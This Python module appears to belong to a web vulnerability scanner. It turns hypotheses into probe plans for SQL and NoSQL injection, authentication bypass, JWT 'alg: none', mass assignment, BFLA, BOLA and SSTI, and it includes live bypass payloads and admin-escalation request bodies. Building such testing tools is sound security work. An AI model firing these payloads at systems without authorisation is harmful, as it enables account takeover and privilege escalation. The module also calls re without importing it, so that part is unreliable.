"""
core/experiment/planner.py
Transforms vulnerability hypotheses into structured, typed experiment plans.
Supports Input Mutation (SQLi, Auth Bypass), Identity Boundary (JWT, Mass Assignment),
and Entity Exposure.
"""

import json
import logging
import urllib.parse
import uuid
from typing import Any, Dict, List, Optional
from core.evidence.models import ProbePurpose
from core.experiment.models import ExperimentPlan, ProbeDefinition

logger = logging.getLogger("ai_asset_discovery.core.experiment.planner")


class ExperimentPlanner:
    """
    Transforms vulnerability hypotheses into structured, typed experiment plans.
    """

    @classmethod
    def plan_boolean_sqli(
        cls,
        target_url: str,
        param_name: str,
        method: str = "GET",
        baseline_val: str = "1",
        body_template: Optional[Dict[str, Any]] = None,
        param_location: str = "query",
        path_template: Optional[str] = None,
        true_payload: Optional[str] = None,
        false_payload: Optional[str] = None,
        **kwargs,
    ) -> ExperimentPlan:
        exp_id = f"exp_sqli_{uuid.uuid4().hex[:8]}"
        is_body = bool(body_template and isinstance(body_template, dict))
        is_path = (param_location == "path") or ("{" in target_url) or (bool(path_template) and f"{{{param_name}}}" in (path_template or ""))

        def _make_body(val: str) -> Optional[str]:
            if not is_body:
                return None
            d = dict(body_template)
            d[param_name] = val
            return json.dumps(d)

        headers = {"Content-Type": "application/json"} if is_body else {}

        if is_path:
            # Build URL overrides for path-parameter injection
            base_val = baseline_val or "sample"
            true_mutation = str(kwargs.get("true_payload") or f"{base_val}_true")
            false_mutation = str(kwargs.get("false_payload") or f"{base_val}_false")
            error_mutation = str(kwargs.get("error_payload") or f"{base_val}'")

            p_template = path_template or target_url
            if f"{{{param_name}}}" in p_template:
                p_base = p_template.replace(f"{{{param_name}}}", urllib.parse.quote(base_val))
                p_true = p_template.replace(f"{{{param_name}}}", urllib.parse.quote(true_mutation))
                p_false = p_template.replace(f"{{{param_name}}}", urllib.parse.quote(false_mutation))
                p_error = p_template.replace(f"{{{param_name}}}", urllib.parse.quote(error_mutation))
            else:
                # Replace matching segment or trailing segment in URL path
                parsed = urllib.parse.urlparse(target_url)
                parts = [seg for seg in parsed.path.split("/") if seg]
                if parts:
                    base_parts = list(parts)
                    base_parts[-1] = urllib.parse.quote(base_val)
                    p_base = urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(base_parts)))

                    true_parts = list(parts)
                    true_parts[-1] = urllib.parse.quote(true_mutation)
                    p_true = urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(true_parts)))

                    false_parts = list(parts)
                    false_parts[-1] = urllib.parse.quote(false_mutation)
                    p_false = urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(false_parts)))

                    error_parts = list(parts)
                    error_parts[-1] = urllib.parse.quote(error_mutation)
                    p_error = urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(error_parts)))
                else:
                    p_base, p_true, p_false, p_error = target_url, target_url, target_url, target_url

            probes = [
                ProbeDefinition(
                    probe_id=f"{exp_id}_baseline",
                    purpose=ProbePurpose.BASELINE,
                    mutation=base_val,
                    method=method,
                    url_override=p_base,
                    headers=headers,
                    expected_effect="Establish baseline normal application state",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_control",
                    purpose=ProbePurpose.CONTROL,
                    mutation=base_val,
                    method=method,
                    url_override=p_base,
                    headers=headers,
                    expected_effect="Baseline stability confirmation trial",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_error",
                    purpose=ProbePurpose.CANARY,
                    mutation=error_mutation,
                    method=method,
                    url_override=p_error,
                    headers=headers,
                    expected_effect="Syntax boundary test for unhandled database error",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_true",
                    purpose=ProbePurpose.TRUE_CONDITION,
                    mutation=true_mutation,
                    method=method,
                    url_override=p_true,
                    headers=headers,
                    expected_effect="Tautology: expect records or normal state preserved",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_false",
                    purpose=ProbePurpose.FALSE_CONDITION,
                    mutation=false_mutation,
                    method=method,
                    url_override=p_false,
                    headers=headers,
                    expected_effect="Contradiction: expect record suppression or state shift",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_confirm",
                    purpose=ProbePurpose.CONFIRMATION,
                    mutation=true_mutation,
                    method=method,
                    url_override=p_true,
                    headers=headers,
                    expected_effect="Repeatability check for true condition",
                ),
            ]
            target_endpoint = p_base
        else:
            probes = [
                ProbeDefinition(
                    probe_id=f"{exp_id}_baseline",
                    purpose=ProbePurpose.BASELINE,
                    mutation=baseline_val,
                    method=method,
                    headers=headers,
                    body=_make_body(baseline_val),
                    expected_effect="Establish baseline normal application state",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_control",
                    purpose=ProbePurpose.CONTROL,
                    mutation=baseline_val,
                    method=method,
                    headers=headers,
                    body=_make_body(baseline_val),
                    expected_effect="Baseline stability confirmation trial",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_true",
                    purpose=ProbePurpose.TRUE_CONDITION,
                    mutation=str(true_payload or f"{baseline_val}_t"),
                    method=method,
                    headers=headers,
                    body=_make_body(str(true_payload or f"{baseline_val}_t")),
                    expected_effect="Tautology: expect records or normal state preserved",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_false",
                    purpose=ProbePurpose.FALSE_CONDITION,
                    mutation=str(false_payload or f"{baseline_val}_f"),
                    method=method,
                    headers=headers,
                    body=_make_body(str(false_payload or f"{baseline_val}_f")),
                    expected_effect="Contradiction: expect record suppression or state shift",
                ),
                ProbeDefinition(
                    probe_id=f"{exp_id}_confirm",
                    purpose=ProbePurpose.CONFIRMATION,
                    mutation=str(true_payload or f"{baseline_val}_t"),
                    method=method,
                    headers=headers,
                    body=_make_body(str(true_payload or f"{baseline_val}_t")),
                    expected_effect="Repeatability check for true condition",
                ),
            ]
            target_endpoint = target_url

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="sqli",
            target=target_endpoint,
            injection_point=param_name,
            hypothesis=f"Parameter '{param_name}' is evaluated in a SQL boolean predicate",
            probes=probes,
            success_criteria=[
                "baseline_stable",
                "negative_filter",
                "true_false_differential",
                "causal_attribution",
                "repeatability",
            ],
            metadata={"severity": "HIGH"},
        )

    @classmethod
    def plan_auth_bypass(
        cls,
        target_url: str,
        identity_param: str = "email",
        password_param: str = "password",
        method: str = "POST",
        body_template: Optional[Dict[str, Any]] = None,
        bypass_payload: Optional[str] = None,
        **kwargs,
    ) -> ExperimentPlan:
        """
        Creates an experiment plan testing for authentication bypass via credential mutation.
        """
        exp_id = f"exp_authbp_{uuid.uuid4().hex[:8]}"
        base_body = dict(body_template or {identity_param: "", password_param: ""})

        def _make_body(u: str, p: str) -> str:
            d = dict(base_body)
            d[identity_param] = u
            d[password_param] = p
            return json.dumps(d)

        headers = {"Content-Type": "application/json"}
        b_payload = str(bypass_payload or "bypass_probe")

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="empty_cred",
                method=method,
                headers=headers,
                body=_make_body("", ""),
                expected_effect="Baseline unauthenticated / failure state",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_control",
                purpose=ProbePurpose.CONTROL,
                mutation="invalid_cred",
                method=method,
                headers=headers,
                body=_make_body("nonexistent_user_99@test.local", "WrongPass_999!"),
                expected_effect="Negative control: must be denied (401/403/failure)",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_true",
                purpose=ProbePurpose.TRUE_CONDITION,
                mutation=b_payload,
                method=method,
                headers=headers,
                body=_make_body(b_payload, "any_password_xyz"),
                expected_effect="Tautology bypass: expect HTTP 200 with session/token",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_confirm",
                purpose=ProbePurpose.CONFIRMATION,
                mutation=b_payload,
                method=method,
                headers=headers,
                body=_make_body(b_payload, "any_password_xyz"),
                expected_effect="Confirmation probe for authentication bypass repeatability",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="auth_bypass",
            target=target_url,
            injection_point=identity_param,
            hypothesis=f"Authentication endpoint allows password check bypass via tautology in '{identity_param}'",
            probes=probes,
            success_criteria=[
                "negative_control_fails",
                "mutation_authenticates",
                "repeatability",
            ],
            metadata={"severity": "CRITICAL"},
        )

    @classmethod
    def plan_jwt_verification(
        cls,
        proving_ground_url: str,
        valid_jwt: str,
        tampered_none_jwt: str,
        method: str = "GET",
    ) -> ExperimentPlan:
        """
        Creates an experiment plan testing JWT signature validation against an identity proving ground.
        """
        exp_id = f"exp_jwt_{uuid.uuid4().hex[:8]}"
        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="no_auth",
                method=method,
                headers={},
                expected_effect="Unauthenticated request: expect 401/403 or unauthenticated context",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_control",
                purpose=ProbePurpose.CONTROL,
                mutation="valid_jwt",
                method=method,
                headers={"Authorization": f"Bearer {valid_jwt}"},
                expected_effect="Valid signed JWT: expect 200 with authenticated identity context",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_attack",
                purpose=ProbePurpose.DETECTION,
                mutation="alg_none",
                method=method,
                headers={"Authorization": f"Bearer {tampered_none_jwt}"},
                expected_effect="Unsigned alg:none JWT: evaluate if accepted without signature",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_confirm",
                purpose=ProbePurpose.CONFIRMATION,
                mutation="alg_none_repeat",
                method=method,
                headers={"Authorization": f"Bearer {tampered_none_jwt}"},
                expected_effect="Confirmation probe for repeatability",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="jwt_signature_bypass",
            target=proving_ground_url,
            injection_point="Authorization",
            hypothesis="Server accepts unsigned JWT tokens with 'alg: none' on identity proving ground",
            probes=probes,
            success_criteria=[
                "proving_ground_valid",
                "tampered_token_accepted",
                "security_context_reproduced",
            ],
            metadata={"severity": "CRITICAL"},
        )

    @classmethod
    def plan_mass_assignment(
        cls,
        registration_url: str,
        proving_ground_url: Optional[str] = None,
        escalation_param: str = "role",
        escalation_val: Any = "admin",
        method: str = "POST",
        body_template: Optional[Dict[str, Any]] = None,
    ) -> ExperimentPlan:
        """
        Creates a two-stage experiment plan testing Mass Assignment privilege escalation.
        Synthesizes robust multi-attribute registration bodies satisfying both username-
        and email-centric APIs, alongside common administrative flags (role, admin, is_admin).
        """
        exp_id = f"exp_mass_{uuid.uuid4().hex[:8]}"
        rnd = uuid.uuid4().hex[:6]
        user_norm = f"user_std_{rnd}"
        user_esc = f"user_esc_{rnd}"
        email_norm = f"{user_norm}@test.local"
        email_esc = f"{user_esc}@test.local"
        pwd = f"PassW0rd_{rnd}!"

        headers = {"Content-Type": "application/json"}

        # Base registration body template
        base_body: Dict[str, Any] = {
            "username": user_norm,
            "email": email_norm,
            "password": pwd,
        }
        if body_template and isinstance(body_template, dict):
            for k, v in body_template.items():
                if k not in base_body:
                    base_body[k] = v

        # Attack body containing privilege escalation candidates
        attack_body = dict(base_body)
        attack_body["username"] = user_esc
        attack_body["email"] = email_esc
        attack_body[escalation_param] = escalation_val

        # Standard administrative attributes across modern API frameworks
        if escalation_param != "admin":
            attack_body["admin"] = True
        if escalation_param != "is_admin":
            attack_body["is_admin"] = True
        if escalation_param != "role":
            attack_body["role"] = "admin"

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="normal_registration",
                method=method,
                headers=headers,
                body=json.dumps(base_body),
                expected_effect="Standard registration: expect standard unprivileged account",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_attack",
                purpose=ProbePurpose.DETECTION,
                mutation=f"{escalation_param}:{escalation_val}",
                method=method,
                headers=headers,
                body=json.dumps(attack_body),
                expected_effect="Escalated registration: evaluate if server accepts privileged attribute",
            ),
        ]
        if proving_ground_url:
            pg_url = re.sub(r"\{[^}]+\}|(?<=/):[a-zA-Z0-9_]+", urllib.parse.quote(str(user_esc)), proving_ground_url)
            probes.append(
                ProbeDefinition(
                    probe_id=f"{exp_id}_confirm",
                    purpose=ProbePurpose.CONFIRMATION,
                    mutation="verify_privilege_consequence",
                    method="GET",
                    url_override=pg_url,
                    expected_effect="Query user entity to verify if privilege escalation was persisted",
                )
            )

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="mass_assignment",
            target=registration_url,
            injection_point=escalation_param,
            hypothesis=f"Client-supplied '{escalation_param}' attribute grants elevated authorization state",
            probes=probes,
            success_criteria=[
                "baseline_standard_privilege",
                "attribute_accepted",
                "privilege_consequence",
            ],
            metadata={"severity": "HIGH", "target_username": user_esc},
        )

    @classmethod
    def plan_bfla_mutation(
        cls,
        target_url: str,
        method: str = "PUT",
        param_name: Optional[str] = None,
        body_template: Optional[Dict[str, Any]] = None,
    ) -> ExperimentPlan:
        """
        Creates an experiment plan testing Broken Function Level Authorization (BFLA)
        on state-mutating (PUT, DELETE, PATCH, POST) endpoints without authentication.
        """
        exp_id = f"exp_bfla_{uuid.uuid4().hex[:8]}"
        rnd = uuid.uuid4().hex[:6]
        headers = {"Content-Type": "application/json"} if method in ("PUT", "POST", "PATCH") else {}

        mutation_body = None
        if method in ("PUT", "POST", "PATCH"):
            mutation_dict: Dict[str, Any] = {}
            if body_template and isinstance(body_template, dict):
                mutation_dict = dict(body_template)
            p_low = (param_name or "").lower()
            if "pass" in p_low or "password" in target_url.lower():
                mutation_dict["password"] = f"SecuredPass_{rnd}!"
            elif "email" in p_low or "email" in target_url.lower():
                mutation_dict["email"] = f"takeover_{rnd}@test.local"
            else:
                mutation_dict["status"] = "updated"
                mutation_dict["role"] = "admin"
            mutation_body = json.dumps(mutation_dict)

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_attack",
                purpose=ProbePurpose.DETECTION,
                mutation="unauthenticated_state_mutation",
                method=method,
                headers=headers,
                body=mutation_body,
                expected_effect="Unauthenticated request to state-mutating endpoint: expect 401/403 denial",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_confirm",
                purpose=ProbePurpose.CONFIRMATION,
                mutation="unauthenticated_state_mutation_repeat",
                method=method,
                headers=headers,
                body=mutation_body,
                expected_effect="Repeatability check for unauthenticated state mutation",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="bfla",
            target=target_url,
            injection_point=param_name or "authorization_boundary",
            hypothesis=f"Server executes state-mutating '{method}' operation without authenticating the principal",
            probes=probes,
            success_criteria=[
                "unauthenticated_principal",
                "state_mutation_succeeded",
                "causal_attribution",
            ],
            metadata={"severity": "CRITICAL" if any(k in target_url.lower() for k in ("password", "delete", "admin")) else "HIGH"},
        )

    @classmethod
    def plan_entity_exposure(
        cls,
        target_url: str,
        method: str = "GET",
    ) -> ExperimentPlan:
        """
        Creates an experiment plan evaluating unauthenticated entity collection exposure.
        """
        exp_id = f"exp_exp_{uuid.uuid4().hex[:8]}"
        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_unauth",
                purpose=ProbePurpose.BASELINE,
                mutation="unauthenticated_read",
                method=method,
                headers={},
                expected_effect="Unauthenticated request: evaluate if identity records are exposed",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="entity_exposure",
            target=target_url,
            injection_point="unauthenticated_endpoint",
            hypothesis="Endpoint dumps protected identity records to unauthenticated requests",
            probes=probes,
            success_criteria=[
                "unauthenticated_access",
                "structured_entity_collection",
                "sensitive_attribute_presence",
                "public_catalog_exclusion",
            ],
            metadata={"severity": "HIGH"},
        )

    @classmethod
    def plan_bola(
        cls,
        target_url: str,
        param_name: str,
        path_template: Optional[str] = None,
        user1_val: str = "1",
        user2_val: str = "2",
        method: str = "GET",
        body_template: Optional[Dict[str, Any]] = None,
    ) -> ExperimentPlan:
        """
        Creates a BOLA/IDOR experiment: User 2 tries to access/mutate User 1's object.
        The executor should be called with User 2's auth headers.
        If a 200 is returned when accessing or modifying another user's object, BOLA is confirmed.
        """
        exp_id = f"exp_bola_{uuid.uuid4().hex[:8]}"

        def _make_url(val: str) -> str:
            t = path_template or target_url
            if f"{{{param_name}}}" in t:
                return t.replace(f"{{{param_name}}}", urllib.parse.quote(str(val)))
            parsed = urllib.parse.urlparse(target_url)
            parts = [seg for seg in parsed.path.split("/") if seg]
            if parts:
                parts[-1] = urllib.parse.quote(str(val))
                return urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(parts)))
            return target_url

        headers = {"Content-Type": "application/json"} if method in ("PUT", "POST", "PATCH") and body_template else {}
        body_str = json.dumps(body_template) if method in ("PUT", "POST", "PATCH") and body_template else None

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_own",
                purpose=ProbePurpose.BASELINE,
                mutation=f"access_own_object_{user2_val}",
                method=method,
                headers=headers,
                body=body_str,
                url_override=_make_url(user2_val),
                expected_effect="Access own object — expect 200",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_cross",
                purpose=ProbePurpose.DETECTION,
                mutation=f"cross_user_access_object_{user1_val}",
                method=method,
                headers=headers,
                body=body_str,
                url_override=_make_url(user1_val),
                expected_effect="Cross-user object access — expect 403/404 if authorization enforced",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_confirm",
                purpose=ProbePurpose.CONFIRMATION,
                mutation=f"cross_user_access_object_{user1_val}_repeat",
                method=method,
                headers=headers,
                body=body_str,
                url_override=_make_url(user1_val),
                expected_effect="Repeatability check for cross-user access",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="bola",
            target=target_url,
            injection_point=param_name,
            hypothesis=f"User 2 can access or mutate User 1's object at '{param_name}' parameter without authorization",
            probes=probes,
            success_criteria=[
                "cross_user_data_accessible",
                "different_user_context",
                "authorization_boundary_crossed",
            ],
            metadata={
                "severity": "CRITICAL",
                "owner": str(user1_val),
                "request_user": str(user2_val),
            },
        )

    @classmethod
    def plan_ssti(
        cls,
        target_url: str,
        param_name: str,
        method: str = "GET",
    ) -> ExperimentPlan:
        exp_id = f"exp_ssti_{uuid.uuid4().hex[:8]}"
        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="test",
                method=method,
                expected_effect="Normal baseline rendering",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_eval_primary",
                purpose=ProbePurpose.DETECTION,
                mutation="${65536*2}",
                method=method,
                expected_effect="Render 131072",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_control",
                purpose=ProbePurpose.CONTROL,
                mutation="${65536*3}",
                method=method,
                expected_effect="Render 196608 (control differential)",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_confirm",
                purpose=ProbePurpose.CONFIRMATION,
                mutation="${65536*2}",
                method=method,
                expected_effect="Confirm repeated evaluation",
            ),
        ]
        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="ssti",
            target=target_url,
            injection_point=param_name,
            hypothesis=f"Parameter '{param_name}' is rendered inside a server-side template engine",
            probes=probes,
            success_criteria=[
                "arithmetic_evaluated",
                "raw_expression_absent",
                "baseline_exclusion",
                "causal_attribution",
            ],
            metadata={"severity": "HIGH"},
        )

    @classmethod
    def plan_nosql_injection(
        cls,
        target_url: str,
        param_name: str,
        method: str = "GET",
        baseline_val: str = "1",
        body_template: Optional[Dict[str, Any]] = None,
        **kwargs,
    ) -> ExperimentPlan:
        """
        Plans a differential NoSQL injection test across JSON body or query parameters.
        True condition: {"$ne": "__nonexistent__"} or [$ne]=__nonexistent__
        False condition: {"$regex": "^canary_nonexistent_[0-9]+$"}
        Error condition: {"$where": "this.nonexistent_syntax_err("}
        """
        exp_id = f"exp_nosqli_{uuid.uuid4().hex[:8]}"
        is_body = bool(body_template and isinstance(body_template, dict))
        headers = {"Content-Type": "application/json"} if is_body else {}

        def _make_body(val: Any) -> Optional[str]:
            if not is_body:
                return None
            d = dict(body_template)
            d[param_name] = val
            return json.dumps(d)

        def _make_url(mutation_suffix: str, is_operator: bool = False, op_key: str = "", op_val: str = "") -> str:
            parsed = urllib.parse.urlparse(target_url)
            qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
            if is_operator:
                qs.pop(param_name, None)
                qs[f"{param_name}[{op_key}]"] = [op_val]
            else:
                qs[param_name] = [str(mutation_suffix)]
            new_query = urllib.parse.urlencode(qs, doseq=True)
            return urllib.parse.urlunparse(parsed._replace(query=new_query))

        if is_body:
            base_body = _make_body(baseline_val)
            ctrl_body = _make_body("canary_nonexistent_987654")
            true_body = _make_body({"$ne": "__nonexistent__"})
            false_body = _make_body({"$regex": "^canary_nonexistent_[0-9]+$"})
            error_body = _make_body({"$where": "this.nonexistent_syntax_err("})
            u_base = u_ctrl = u_true = u_false = u_error = None
        else:
            base_body = ctrl_body = true_body = false_body = error_body = None
            u_base = _make_url(baseline_val)
            u_ctrl = _make_url("canary_nonexistent_987654")
            u_true = _make_url("", is_operator=True, op_key="$ne", op_val="__nonexistent__")
            u_false = _make_url("", is_operator=True, op_key="$regex", op_val="^canary_nonexistent_[0-9]+$")
            u_error = _make_url("'", is_operator=True, op_key="$where", op_val="syntax_err(")

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="baseline_value",
                method=method,
                url_override=u_base,
                headers=headers,
                body=base_body,
                expected_effect="Normal baseline application response",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_control",
                purpose=ProbePurpose.CONTROL,
                mutation="nonexistent_value",
                method=method,
                url_override=u_ctrl,
                headers=headers,
                body=ctrl_body,
                expected_effect="Negative control probe with non-matching canary",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_true",
                purpose=ProbePurpose.TRUE_CONDITION,
                mutation='{"$ne": "__nonexistent__"}',
                method=method,
                url_override=u_true,
                headers=headers,
                body=true_body,
                expected_effect="True condition document expansion via NoSQL inequality operator",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_false",
                purpose=ProbePurpose.FALSE_CONDITION,
                mutation='{"$regex": "^canary_nonexistent_[0-9]+$"}',
                method=method,
                url_override=u_false,
                headers=headers,
                body=false_body,
                expected_effect="False condition query suppression via non-matching regex",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_error",
                purpose=ProbePurpose.ERROR_INDUCING,
                mutation='{"$where": "syntax_err("}',
                method=method,
                url_override=u_error,
                headers=headers,
                body=error_body,
                expected_effect="Syntax error induction against document store parser",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="nosqli",
            target=target_url,
            injection_point=param_name,
            hypothesis=f"Parameter '{param_name}' is vulnerable to NoSQL document store injection via operator expression tampering",
            probes=probes,
            success_criteria=[
                "negative_filter",
                "differential_or_auth_bypass",
                "causal_attribution",
            ],
            metadata={"severity": "HIGH"},
        )

    @classmethod
    def plan_nosql_auth_bypass(
        cls,
        target_url: str,
        identity_param: str = "username",
        password_param: str = "password",
        method: str = "POST",
        body_template: Optional[Dict[str, Any]] = None,
        **kwargs,
    ) -> ExperimentPlan:
        """
        Plans a NoSQL credential injection authentication bypass experiment.
        Mutates identity/password into {"$gt": ""} or {"$ne": null}.
        """
        exp_id = f"exp_nosql_authbp_{uuid.uuid4().hex[:8]}"
        is_json = bool(body_template and isinstance(body_template, dict)) or ("json" in target_url.lower())
        headers = {"Content-Type": "application/json"} if is_json else {"Content-Type": "application/x-www-form-urlencoded"}

        def _make_body(u_val: Any, p_val: Any) -> str:
            if is_json:
                d = dict(body_template or {identity_param: "", password_param: ""})
                d[identity_param] = u_val
                d[password_param] = p_val
                return json.dumps(d)
            else:
                if isinstance(u_val, dict):
                    u_key = next(iter(u_val.keys()), "$ne")
                    u_str = f"{identity_param}[{u_key}]={urllib.parse.quote(str(u_val[u_key]))}"
                else:
                    u_str = f"{identity_param}={urllib.parse.quote(str(u_val))}"
                if isinstance(p_val, dict):
                    p_key = next(iter(p_val.keys()), "$ne")
                    p_str = f"{password_param}[{p_key}]={urllib.parse.quote(str(p_val[p_key]))}"
                else:
                    p_str = f"{password_param}={urllib.parse.quote(str(p_val))}"
                return f"{u_str}&{p_str}"

        probes = [
            ProbeDefinition(
                probe_id=f"{exp_id}_baseline",
                purpose=ProbePurpose.BASELINE,
                mutation="empty_cred",
                method=method,
                headers=headers,
                body=_make_body("", ""),
                expected_effect="Baseline unauthenticated / failure state",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_control",
                purpose=ProbePurpose.CONTROL,
                mutation="invalid_cred",
                method=method,
                headers=headers,
                body=_make_body("nonexistent_user_999@test.local", "WrongPassword_999!"),
                expected_effect="Negative control: must be rejected with 401/403/invalid",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_true_ne",
                purpose=ProbePurpose.TRUE_CONDITION,
                mutation='{"$ne": "__nonexistent__"}',
                method=method,
                headers=headers,
                body=_make_body({"$ne": "__nonexistent__"}, {"$ne": "__nonexistent__"}),
                expected_effect="NoSQL inequality operator bypass yielding authenticated context",
            ),
            ProbeDefinition(
                probe_id=f"{exp_id}_true_gt",
                purpose=ProbePurpose.TRUE_CONDITION,
                mutation='{"$gt": ""}',
                method=method,
                headers=headers,
                body=_make_body({"$gt": ""}, {"$gt": ""}),
                expected_effect="NoSQL greater-than operator bypass yielding authenticated context",
            ),
        ]

        return ExperimentPlan(
            experiment_id=exp_id,
            vulnerability="nosqli",
            target=target_url,
            injection_point=identity_param,
            hypothesis=f"Authentication endpoint is vulnerable to NoSQL authentication bypass via document operator query injection in '{identity_param}' and '{password_param}'",
            probes=probes,
            success_criteria=[
                "negative_filter",
                "differential_or_auth_bypass",
                "causal_attribution",
            ],
            metadata={"severity": "CRITICAL"},
        )
